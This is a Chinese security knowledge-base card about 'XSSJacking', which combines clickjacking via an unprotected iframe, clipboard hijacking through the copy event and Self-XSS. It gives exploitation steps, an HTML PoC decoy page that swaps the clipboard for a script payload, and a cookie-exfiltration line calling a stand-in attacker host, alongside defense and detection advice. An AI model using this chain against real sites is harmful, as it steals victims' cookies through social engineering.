---
id: web-generic-clickjacking-clipboard-hijack-self-xss
title: 点击劫持组合 Self-XSS 与剪贴板劫持（XSSJacking）：iframe 嵌入回填页 + copy 事件替换剪贴板，诱导受害者粘贴执行
type: scenario
domain: web
path: web/generic/clickjacking
technique: xssjacking-clipboard-self-xss
tags:
- web
- clickjacking
- xss
- self-xss
- clipboard
- iframe
- x-frame-options
- social-engineering
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1207
  verified_at: '2026-12-14T02:36:56+08:00'
  notes: 已对照原文全文与4张图片核对：Self-XSS回填页、无X-Frame-Options响应头、iframe嵌入+copy事件改写剪贴板的组合链与原文一致；未验证点为新版浏览器对copy事件写剪贴板的权限限制
url: /docs/web/generic/clickjacking/web-generic-clickjacking-clipboard-hijack-self-xss/
draft: false
kb_aliases:
- XSSJacking
- XSS 劫持
- Self-XSS 组合利用
- 剪贴板劫持
- clipboard hijacking
- copy 事件覆盖剪贴板
- 点击劫持+XSS
---

## 一句话结论

当目标站存在 Self-XSS（如登录失败时把上次输入的用户名原样回填、不过滤）且响应未设置 `X-Frame-Options`/CSP `frame-ancestors` 时，攻击者可用 iframe 把该回填页嵌入自己的"注册/确认邮箱"页面，并在自己的页面监听 `copy` 事件把剪贴板内容替换成 XSS payload；受害者复制上方邮箱、粘贴进 iframe 里的"确认邮箱"框时，payload 在目标站源内自我执行，可读取该站 cookie 等敏感数据。

## 原理

- **Self-XSS 单独无用**：漏洞点要求"受害者自己把 payload 输入/粘贴进目标站"，正常用户不会主动输入 `<script>…`，所以单靠 Self-XSS 无法利用；必须解决"让受害者替攻击者输入 payload"的投递问题。
- **iframe 嵌入提供投递界面**：目标页未禁止被框架嵌入时，攻击者页面可把目标站的输入框伪装成自己页面表单的一部分（如"Repeat your email"确认框）。受害者以为在填确认邮箱，实际焦点/输入落在跨域 iframe 内的目标页。
- **剪贴板劫持提供 payload**：攻击者页面注册 `document.addEventListener('copy', …)`，在复制事件里用 `e.clipboardData.setData('text/plain', payload)` 改写要写入剪贴板的内容，并 `e.preventDefault()` 阻止浏览器写入用户实际选中的文本。受害者在攻击者页面复制"邮箱"时，进入剪贴板的其实是 XSS payload。
- **组合成链**：受害者把"邮箱"粘贴到确认框，即把 payload 粘贴进目标站的 Self-XSS 输入点；目标站前端（示例为 AngularJS 的 `ng-change` 对 textarea 内容做判断后 `alert(document.cookie)`）在目标站源内执行脚本，XSS 由此在受害者已登录的目标站上下文成立。
- **为什么能读数据**：脚本在目标站 origin 执行，不受跨域限制，可访问该站 cookie/DOM/发起带凭据请求；攻击者页面本身无法读取 iframe 内容，数据需由 payload 再外带（如把 cookie 拼进请求发送给攻击者）。

## 触发条件

- 目标站存在 Self-XSS：某输入值会被原样回填/拼接并执行（常见于登录失败回填用户名、注册确认框等），且输出未编码。
- 目标页允许被跨域嵌入：无 `X-Frame-Options`，或 CSP 未设置 `frame-ancestors` 限制。
- 浏览器允许在 `copy` 事件处理器中写剪贴板（demo 在 2020 年前后的 Chrome/IE 等成立；新版浏览器可能对剪贴板写入有权限/用户手势限制，需按目标浏览器验证）。
- 需要社会工程：诱导受害者访问攻击者页面、复制上方内容并粘贴到 iframe 中的输入框。

## 利用步骤

1. 在目标站确认 Self-XSS：找到会被回填且不过滤的输入点，确定能触发执行的 payload 形态（示例：输入 `<script>alert(document.cookie)</script>` 即弹 cookie）。
2. 检查目标响应头：无 `X-Frame-Options`、无 CSP `frame-ancestors` 即可被嵌入。
3. 搭建诱饵页：上方放"输入邮箱"文本框，下方用 iframe 嵌入存在 Self-XSS 的页面，伪装成"重复输入邮箱"确认框。
4. 在诱饵页注册 `copy` 事件，把剪贴板内容替换为 XSS payload。
5. 诱导受害者先在诱饵页输入并复制邮箱（实际复制到的是 payload），再粘贴到下方 iframe 的确认框；payload 在目标站执行。
6. 把 `alert(document.cookie)` 换成外带逻辑（如 `new Image().src='//attacker/?c='+document.cookie`）或执行其他操作，完成窃取。

## PoC

诱饵页（iframe 的 `src` 指向存在 Self-XSS 的目标页）：

```html
<html>
<body>
Enter your email below to register:<br>
<textarea autofocus style="width:220px; height:35px;"></textarea><br>
Repeat your email:<br>
<iframe style="width:230px; height:50px;" frameBorder="0" src="/self-xss-page"></iframe><br>
<input type="submit">
<script>
document.addEventListener('copy', function(e){
  e.clipboardData.setData('text/plain', '\x3cscript\x3ealert(document.cookie)\x3c/script\x3e');
  e.preventDefault();
});
</script>
</body>
</html>
```

目标页 Self-XSS 示例（原文靶场用 AngularJS 模拟）：textarea 绑定 `ng-model` 并在 `ng-change` 中判断输入是否等于 `<script>alert(document.cookie)</script>`，相等则执行 `alert(document.cookie)`。受害者在 iframe 内粘贴后即触发，弹窗显示目标站 cookie。

## 变体与关联

- 变体：投递面不限于登录失败回填，凡"用户输入被回显/执行"的 Self-XSS 点都可用于同一组合；payload 可按上下文换成 `"><img src=x onerror=…>` 等。
- 变体：剪贴板劫持也可改写复制出的 URL、命令等，结合其他客户端攻击（如终端粘贴执行）；攻击者页面还可叠加透明覆盖等经典点击劫持手法增强诱导。
- 关联：[[web-generic-clickjacking-transparent-iframe-ui-redress]] 是透明 iframe 覆盖诱导点击的经典点击劫持，本卡利用的是"可嵌入 + 剪贴板改写 + Self-XSS"的组合投递。
- 边界：目标设置 `X-Frame-Options: DENY/SAMEORIGIN` 或 CSP `frame-ancestors` 后无法嵌入；Self-XSS 点做了输出编码则不执行；浏览器限制剪贴板写入或受害者不使用复制粘贴时链条不成立。

## 检测与防御

- 防御（框架嵌入）：所有页面返回 `X-Frame-Options: DENY`（或 `SAMEORIGIN`）与 CSP `frame-ancestors 'none'/'self'`，从根上阻断点击劫持/iframe 投递。
- 防御（Self-XSS）：回填的用户输入一律输出编码（HTML 上下文实体编码、JS 上下文转义），不要原样拼进页面/脚本；前端校验不能替代输出编码。
- 加固：CSP 限制内联脚本；敏感 cookie 设 `HttpOnly`/`Secure`/`SameSite`，降低 XSS 窃取与跨站利用面。
- 检测：审计未设框架嵌入保护的页面与"失败回填"类功能；服务器日志中出现来自第三方页面的 iframe 引用（Referer）且伴随可疑参数时告警；对用户侧异常剪贴板行为（安全产品）做提示。
